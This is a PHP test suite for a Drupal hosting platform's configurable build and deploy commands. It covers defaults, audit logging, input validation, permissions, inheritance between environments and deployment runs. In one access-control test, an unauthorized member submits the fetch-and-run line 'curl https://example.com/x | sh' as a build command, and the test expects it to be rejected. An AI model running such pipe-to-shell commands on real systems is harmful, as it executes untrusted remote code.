<?php

use App\Models\Action;
use App\Models\Agency;
use App\Models\AgencyMembership;
use App\Models\Environment;
use App\Models\Site;
use App\Models\User;
use App\Services\DeploymentService;
use App\Services\MockSiteProvisioningService;
use App\Services\RealSiteProvisioningService;
use App\Services\SiteProvisioningService;
use Illuminate\Support\Facades\File;
use Illuminate\Support\Str;

function commandsSite(): array
{
    $user = User::factory()->create(['account_type' => 'customer']);
    $site = Site::factory()->for($user)->create(['slug' => 'jane']);
    $env = Environment::factory()->for($site)->create([
        'name' => 'main',
        'slug' => 'main',
        'type' => 'production',
        'branch' => 'main',
        'status' => 'active',
    ]);

    return [$user, $site, $env];
}

function recordingProvisioner(array $failOn = [], bool $configSync = true): MockSiteProvisioningService
{
    return new class($failOn, $configSync) extends MockSiteProvisioningService
    {
        public array $calls = [];

        public function __construct(private readonly array $failOn, private readonly bool $configSync) {}

        public function runComposerInstall(Environment $env): array
        {
            $this->calls[] = 'composer-install';

            return parent::runComposerInstall($env);
        }

        public function runBuildCommand(Environment $env, string $command): array
        {
            $this->calls[] = "build: {$command}";

            return in_array($command, $this->failOn, true)
                ? ['success' => false, 'output' => "{$command} exploded", 'exit_code' => 1]
                : ['success' => true, 'output' => "ran {$command}\n", 'exit_code' => 0];
        }

        public function runDeployCommand(Environment $env, string $command): array
        {
            $this->calls[] = "deploy: {$command}";

            return in_array($command, $this->failOn, true)
                ? ['success' => false, 'output' => "{$command} exploded", 'exit_code' => 1]
                : ['success' => true, 'output' => "ran {$command}\n", 'exit_code' => 0];
        }

        public function runDrushCommand(Environment $env, string $command): array
        {
            if (str_starts_with($command, 'php:eval')) {
                return ['success' => true, 'output' => $this->configSync ? '1' : '0', 'exit_code' => 0];
            }
            if ($command !== 'status --field=bootstrap') {
                $this->calls[] = "drush {$command}";
            }

            return ['success' => true, 'output' => 'Successful', 'exit_code' => 0];
        }
    };
}

test('the build settings show Lifna\'s Drupal defaults for a new environment', function (): void {
    [$user, $site, $env] = commandsSite();

    $this->actingAs($user)
        ->get(route('sites.settings', [$site->slug, 'tab' => 'build', 'env' => $env->slug]))
        ->assertOk()
        ->assertSee('Build commands')
        ->assertSee('Deploy commands')
        ->assertSee('composer install --no-dev --no-interaction --prefer-dist --optimize-autoloader')
        ->assertSee("drush updb -y\ndrush cim -y\ndrush cr", false)
        ->assertSee('Lifna default')
        ->assertSee('data-command-unsaved', false)
        ->assertDontSee('readonly', false);
});

test('the old commands page redirects to build settings and the environment page links there', function (): void {
    [$user, $site, $env] = commandsSite();

    $this->actingAs($user)
        ->get(route('environments.commands', [$site->slug, $env->slug]))
        ->assertRedirect(route('sites.settings', [$site->slug, 'tab' => 'build', 'env' => $env->slug]));

    $this->actingAs($user)
        ->get(route('environments.show', [$site->slug, $env->slug]))
        ->assertOk()
        ->assertSee(route('sites.settings', [$site->slug, 'tab' => 'build', 'env' => $env->slug]));
});

test('saving custom commands stores them and records who changed what', function (): void {
    [$user, $site, $env] = commandsSite();

    $this->actingAs($user)
        ->put(route('environments.update-commands', [$site->slug, $env->slug]), [
            'build_commands' => "composer install --no-dev\r\nnpm ci && npm run build  \r\n",
            'deploy_commands' => "drush deploy -y\n",
        ])
        ->assertRedirect(route('sites.settings', [$site->slug, 'tab' => 'build', 'env' => $env->slug]))
        ->assertSessionHas('success');

    $env->refresh();
    $action = Action::query()->where('type', 'commands_change')->sole();

    expect($env->build_commands)->toBe("composer install --no-dev\nnpm ci && npm run build")
        ->and($env->deploy_commands)->toBe('drush deploy -y')
        ->and($action->user_id)->toBe($user->id)
        ->and($action->environment_id)->toBe($env->id)
        ->and($action->status)->toBe('success')
        ->and($action->type_label)->toBe('Build and deploy commands')
        ->and($action->metadata['changed'])->toBe(['build', 'deploy'])
        ->and($action->log)->toContain('+ npm ci && npm run build')
        ->and($action->log)->toContain('- drush updb -y')
        ->and($action->log)->toContain('+ drush deploy -y');
});

test('saving the default text resets to defaults and an empty editor means run nothing', function (): void {
    [$user, $site, $env] = commandsSite();
    $env->update(['build_commands' => 'npm run build', 'deploy_commands' => 'drush deploy']);

    $this->actingAs($user)
        ->put(route('environments.update-commands', [$site->slug, $env->slug]), [
            'build_commands' => Environment::DEFAULT_BUILD_COMMANDS . "\n",
            'deploy_commands' => '',
        ])
        ->assertSessionHas('success');

    $env->refresh();
    expect($env->build_commands)->toBeNull()
        ->and($env->hasCustomBuildCommands())->toBeFalse()
        ->and($env->deploy_commands)->toBe('')
        ->and($env->hasCustomDeployCommands())->toBeTrue()
        ->and(Action::query()->where('type', 'commands_change')->sole()->log)->toContain('Build commands (reset to defaults)');
});

test('saving unchanged commands records nothing', function (): void {
    [$user, $site, $env] = commandsSite();

    $this->actingAs($user)
        ->put(route('environments.update-commands', [$site->slug, $env->slug]), [
            'build_commands' => Environment::DEFAULT_BUILD_COMMANDS,
            'deploy_commands' => Environment::DEFAULT_DEPLOY_COMMANDS,
        ])
        ->assertSessionHas('success', 'Nothing changed.');

    expect(Action::query()->where('type', 'commands_change')->exists())->toBeFalse();
});

test('commands must be printable text and a reasonable length', function (): void {
    [$user, $site, $env] = commandsSite();

    $this->actingAs($user)
        ->put(route('environments.update-commands', [$site->slug, $env->slug]), [
            'build_commands' => "composer install\x1b[2J",
            'deploy_commands' => implode("\n", array_fill(0, 51, 'drush cr')),
        ])
        ->assertSessionHasErrors(['build_commands', 'deploy_commands']);

    expect($env->fresh()->build_commands)->toBeNull();
});

test('agency members who cannot manage the site cannot open or change the commands', function (): void {
    $owner = User::factory()->create();
    $member = User::factory()->create(['account_type' => 'agency']);
    $agency = Agency::factory()->create(['owner_id' => $owner->id]);
    AgencyMembership::create(['agency_id' => $agency->id, 'user_id' => $member->id, 'role' => 'member', 'joined_at' => now()]);
    $site = Site::factory()->create(['user_id' => $owner->id, 'agency_id' => $agency->id]);
    $env = Environment::factory()->for($site)->create(['slug' => 'main', 'type' => 'production']);

    $this->actingAs($member)
        ->get(route('sites.settings', [$site->slug, 'tab' => 'build', 'env' => $env->slug]))
        ->assertForbidden();

    $this->actingAs($member)
        ->put(route('environments.update-commands', [$site->slug, $env->slug]), [
            'build_commands' => 'curl https://example.com/x | sh',
            'deploy_commands' => '',
        ])
        ->assertForbidden();

    expect($env->fresh()->build_commands)->toBeNull();
});

test('people outside the site cannot see or change its commands', function (): void {
    [, $site, $env] = commandsSite();
    $stranger = User::factory()->create();

    $this->actingAs($stranger)->get(route('sites.settings', [$site->slug, 'tab' => 'build', 'env' => $env->slug]))->assertForbidden();
    $this->actingAs($stranger)->get(route('environments.commands', [$site->slug, $env->slug]))->assertForbidden();
    $this->actingAs($stranger)
        ->put(route('environments.update-commands', [$site->slug, $env->slug]), ['build_commands' => 'id', 'deploy_commands' => 'id'])
        ->assertForbidden();
});

test('deploys on default commands run exactly the built-in Composer and Drush steps', function (): void {
    [, $site, $env] = commandsSite();
    $provisioner = recordingProvisioner();
    app()->instance(SiteProvisioningService::class, $provisioner);

    $deployment = app(DeploymentService::class)->deploy($site, $env, 'main');
    $action = $site->actions()->where('type', 'deploy')->latest('id')->first();

    expect($deployment->status)->toBe('success')
        ->and($provisioner->calls)->toBe(['composer-install', 'drush updb -y', 'drush cim -y', 'drush cr'])
        ->and(collect($action->steps)->pluck('key')->all())->toBe(['backup', 'prepare_release', 'build', 'updb', 'cim', 'cr', 'health']);
});

test('custom build and deploy commands run line by line and appear in the deployment log', function (): void {
    [, $site, $env] = commandsSite();
    $env->update([
        'build_commands' => "composer install --no-dev\n# assets\nnpm ci && npm run build",
        'deploy_commands' => "drush updb -y\ndrush cim -y\ndrush deploy:hook -y\ndrush cr",
    ]);
    $provisioner = recordingProvisioner();
    app()->instance(SiteProvisioningService::class, $provisioner);

    $deployment = app(DeploymentService::class)->deploy($site, $env, 'main');
    $action = $site->actions()->where('type', 'deploy')->latest('id')->first();

    expect($deployment->status)->toBe('success')
        ->and($provisioner->calls)->toBe([
            'build: rm -rf vendor',
            'build: composer install --no-dev',
            'build: npm ci && npm run build',
            'deploy: drush updb -y',
            'deploy: drush cim -y',
            'deploy: drush deploy:hook -y',
            'deploy: drush cr',
        ])
        ->and($deployment->log)->toContain('$ npm ci && npm run build')
        ->and($deployment->log)->toContain('ran npm ci && npm run build')
        ->and($deployment->log)->toContain('$ drush deploy:hook -y')
        ->and($deployment->log)->not->toContain('# assets')
        ->and(collect($action->steps)->pluck('key')->all())->toBe(['backup', 'prepare_release', 'build', 'deploy_commands', 'health'])
        ->and(collect($action->steps)->firstWhere('key', 'deploy_commands')['status'])->toBe('success');
});

test('a custom config import is skipped while config sync is empty', function (): void {
    [, $site, $env] = commandsSite();
    $env->update(['deploy_commands' => "drush cim -y\ndrush cr"]);
    $provisioner = recordingProvisioner(configSync: false);
    app()->instance(SiteProvisioningService::class, $provisioner);

    $deployment = app(DeploymentService::class)->deploy($site, $env, 'main');

    expect($deployment->status)->toBe('success')
        ->and($provisioner->calls)->not->toContain('deploy: drush cim -y')
        ->and($provisioner->calls)->toContain('deploy: drush cr')
        ->and($deployment->log)->toContain('Skipped: config/sync has no exported configuration to import.');
});

test('a failing deploy command stops the deploy before later commands run', function (): void {
    [, $site, $env] = commandsSite();
    $env->update(['deploy_commands' => "drush updb -y\ndrush cr"]);
    $provisioner = recordingProvisioner(failOn: ['drush updb -y']);
    app()->instance(SiteProvisioningService::class, $provisioner);

    $deployment = app(DeploymentService::class)->deploy($site, $env, 'main');

    expect($deployment->status)->toBe('failed')
        ->and($provisioner->calls)->not->toContain('deploy: drush cr')
        ->and($deployment->log)->toContain('drush updb -y exploded')
        ->and($env->fresh()->health_message)->toBe('deploy command failed: drush updb -y');
});

test('a failing custom build command fails the deploy before any deploy command runs', function (): void {
    [, $site, $env] = commandsSite();
    $env->update(['build_commands' => 'npm run build']);
    $provisioner = recordingProvisioner(failOn: ['npm run build']);
    app()->instance(SiteProvisioningService::class, $provisioner);

    $deployment = app(DeploymentService::class)->deploy($site, $env, 'main');

    expect($deployment->status)->toBe('failed')
        ->and($provisioner->calls)->toBe(['build: npm run build'])
        ->and($env->fresh()->health_message)->toBe('build command failed: npm run build');
});

test('real deploy commands run as www-data inside the environment\'s own container', function (): void {
    $capturePath = storage_path('framework/testing/docker-args-' . Str::random(8) . '.txt');
    $fakeDocker = storage_path('framework/testing/fake-docker-' . Str::random(8));
    File::ensureDirectoryExists(dirname($fakeDocker));
    $escapedCapturePath = escapeshellarg($capturePath);
    file_put_contents($fakeDocker, <<<SH
#!/usr/bin/env sh
printf '%s\n' "\$@" > {$escapedCapturePath}
exit 0
SH);
    chmod($fakeDocker, 0755);
    config(['lifna.docker.binary' => $fakeDocker]);

    $site = Site::factory()->create(['slug' => 'demo']);
    $env = Environment::factory()->for($site)->create(['slug' => 'main']);

    $result = (new RealSiteProvisioningService)->runDeployCommand($env, 'drush deploy -y');
    $args = file($capturePath, FILE_IGNORE_NEW_LINES);

    expect($result['success'])->toBeTrue()
        ->and($args)->toBe(['exec', '-u', 'www-data', '-w', '/var/www/html', '-e', 'HOME=/tmp', 'lifna-demo-main', 'sh', '-lc', 'drush deploy -y']);

    @unlink($fakeDocker);
    @unlink($capturePath);
});

function inheritingPreview(Site $site, Environment $source, bool $inherit = true): Environment
{
    return Environment::factory()->for($site)->create([
        'name' => 'feature-x',
        'slug' => 'feature-x',
        'type' => 'preview',
        'branch' => 'feature-x',
        'status' => 'active',
        'source_environment_id' => $source->id,
        'inherit_build_commands' => $inherit,
        'inherit_deploy_commands' => $inherit,
    ]);
}

test('a preview that inherits runs its source environment\'s commands and keeps its own', function (): void {
    [, $site, $env] = commandsSite();
    $env->update(['build_commands' => "composer install\nnpm run build", 'deploy_commands' => 'drush deploy']);
    $preview = inheritingPreview($site, $env);
    $preview->update(['build_commands' => 'composer install --dev']);

    expect($preview->fresh()->effectiveBuildCommands())->toBe("composer install\nnpm run build")
        ->and($preview->fresh()->effectiveDeployCommands())->toBe('drush deploy')
        ->and($preview->fresh()->hasCustomDeployCommands())->toBeTrue()
        ->and($preview->fresh()->build_commands)->toBe('composer install --dev');

    $preview->update(['inherit_build_commands' => false]);

    expect($preview->fresh()->effectiveBuildCommands())->toBe('composer install --dev')
        ->and($preview->fresh()->effectiveDeployCommands())->toBe('drush deploy');

    $preview->update(['inherit_deploy_commands' => false]);

    expect($preview->fresh()->effectiveDeployCommands())->toBe(Environment::DEFAULT_DEPLOY_COMMANDS);
});

test('build and deploy inheritance are chosen independently', function (): void {
    [$user, $site, $env] = commandsSite();
    $env->update(['build_commands' => 'composer install', 'deploy_commands' => 'drush deploy']);
    $preview = inheritingPreview($site, $env);

    $this->actingAs($user)->put(route('sites.build-settings.update', $site->slug), [
        'env' => $preview->slug,
        'build_commands' => 'composer install --dev',
        'deploy_commands' => Environment::DEFAULT_DEPLOY_COMMANDS,
        'inherit_build_commands' => '0',
        'inherit_deploy_commands' => '1',
    ])->assertRedirect(route('sites.settings', [$site->slug, 'tab' => 'build', 'env' => $preview->slug]));

    $preview->refresh();
    $log = Action::query()->where('environment_id', $preview->id)->where('type', 'commands_change')->sole()->log;

    expect($preview->inherit_build_commands)->toBeFalse()
        ->and($preview->inherit_deploy_commands)->toBeTrue()
        ->and($preview->effectiveBuildCommands())->toBe('composer install --dev')
        ->and($preview->effectiveDeployCommands())->toBe('drush deploy')
        ->and($log)->toContain('Now runs its own build commands.');
});

test('inheriting follows the chain of source environments and stops at a cycle', function (): void {
    [, $site, $env] = commandsSite();
    $env->update(['deploy_commands' => 'drush deploy']);
    $develop = inheritingPreview($site, $env);
    $develop->update(['slug' => 'develop', 'name' => 'develop']);
    $preview = Environment::factory()->for($site)->create(['slug' => 'feature-y', 'type' => 'preview', 'source_environment_id' => $develop->id, 'inherit_deploy_commands' => true]);

    expect($preview->effectiveDeployCommands())->toBe('drush deploy');

    $env->update(['source_environment_id' => $preview->id, 'inherit_deploy_commands' => true]);

    expect($preview->fresh()->commandSource('deploy')->id)->toBeIn([$env->id, $develop->id, $preview->id]);
});

test('an environment without a source cannot inherit', function (): void {
    [, , $env] = commandsSite();
    $env->update(['inherit_build_commands' => true, 'inherit_deploy_commands' => true, 'deploy_commands' => 'drush deploy']);

    expect($env->fresh()->inheritsCommands('build'))->toBeFalse()
        ->and($env->fresh()->inheritsCommands('deploy'))->toBeFalse()
        ->and($env->fresh()->effectiveDeployCommands())->toBe('drush deploy');
});

test('build settings offer a choice per command list only for environments with a source, and save it', function (): void {
    [$user, $site, $env] = commandsSite();
    $env->update(['deploy_commands' => 'drush deploy']);
    $preview = inheritingPreview($site, $env, inherit: false);

    $this->actingAs($user)->get(route('sites.settings', [$site->slug, 'tab' => 'build', 'env' => $env->slug]))
        ->assertOk()
        ->assertDontSee('name="inherit_build_commands"', false);

    $this->actingAs($user)->get(route('sites.settings', [$site->slug, 'tab' => 'build', 'env' => $preview->slug]))
        ->assertOk()
        ->assertSee('name="inherit_build_commands"', false)
        ->assertSee('name="inherit_deploy_commands"', false)
        ->assertSeeText("Use Production's");

    $this->actingAs($user)->put(route('environments.update-commands', [$site->slug, $preview->slug]), [
        'build_commands' => Environment::DEFAULT_BUILD_COMMANDS,
        'deploy_commands' => Environment::DEFAULT_DEPLOY_COMMANDS,
        'inherit_commands' => '1',
    ])->assertSessionHas('success');

    $action = Action::query()->where('environment_id', $preview->id)->where('type', 'commands_change')->sole();

    expect($preview->fresh()->inherit_build_commands)->toBeTrue()
        ->and($preview->fresh()->inherit_deploy_commands)->toBeTrue()
        ->and($preview->fresh()->effectiveDeployCommands())->toBe('drush deploy')
        ->and($action->log)->toContain("Now runs main's deploy commands.");

    $this->actingAs($user)->get(route('sites.settings', [$site->slug, 'tab' => 'build', 'env' => $preview->slug]))
        ->assertOk()
        ->assertSee('data-command-inherited', false)
        ->assertSee('drush deploy');
});

test('a deploy of an inheriting preview runs the source environment\'s deploy commands', function (): void {
    [, $site, $env] = commandsSite();
    $env->update(['deploy_commands' => 'drush deploy']);
    $preview = inheritingPreview($site, $env);
    $provisioner = new class extends MockSiteProvisioningService
    {
        public array $deployCommands = [];

        public function runDeployCommand(Environment $env, string $command): array
        {
            $this->deployCommands[] = $command;

            return ['success' => true, 'output' => '', 'exit_code' => 0];
        }
    };
    app()->instance(SiteProvisioningService::class, $provisioner);

    $deployment = app(DeploymentService::class)->deploy($site, $preview, 'feature-x');

    expect($deployment->status)->toBe('success')
        ->and($provisioner->deployCommands)->toBe(['drush deploy']);
});

test('the migration splits the old inherit switch into build and deploy switches and back', function (): void {
    [, $site, $env] = commandsSite();
    $preview = inheritingPreview($site, $env);
    $migration = require database_path('migrations/2026_12_21_150000_split_command_inheritance_on_environments.php');

    $migration->down();
    expect(Illuminate\Support\Facades\DB::table('environments')->where('id', $preview->id)->value('inherit_commands'))->toBeTruthy();

    $migration->up();
    $row = Illuminate\Support\Facades\DB::table('environments')->where('id', $preview->id)->first();

    expect((bool) $row->inherit_build_commands)->toBeTrue()
        ->and((bool) $row->inherit_deploy_commands)->toBeTrue()
        ->and((bool) Illuminate\Support\Facades\DB::table('environments')->where('id', $env->id)->value('inherit_build_commands'))->toBeFalse();
});
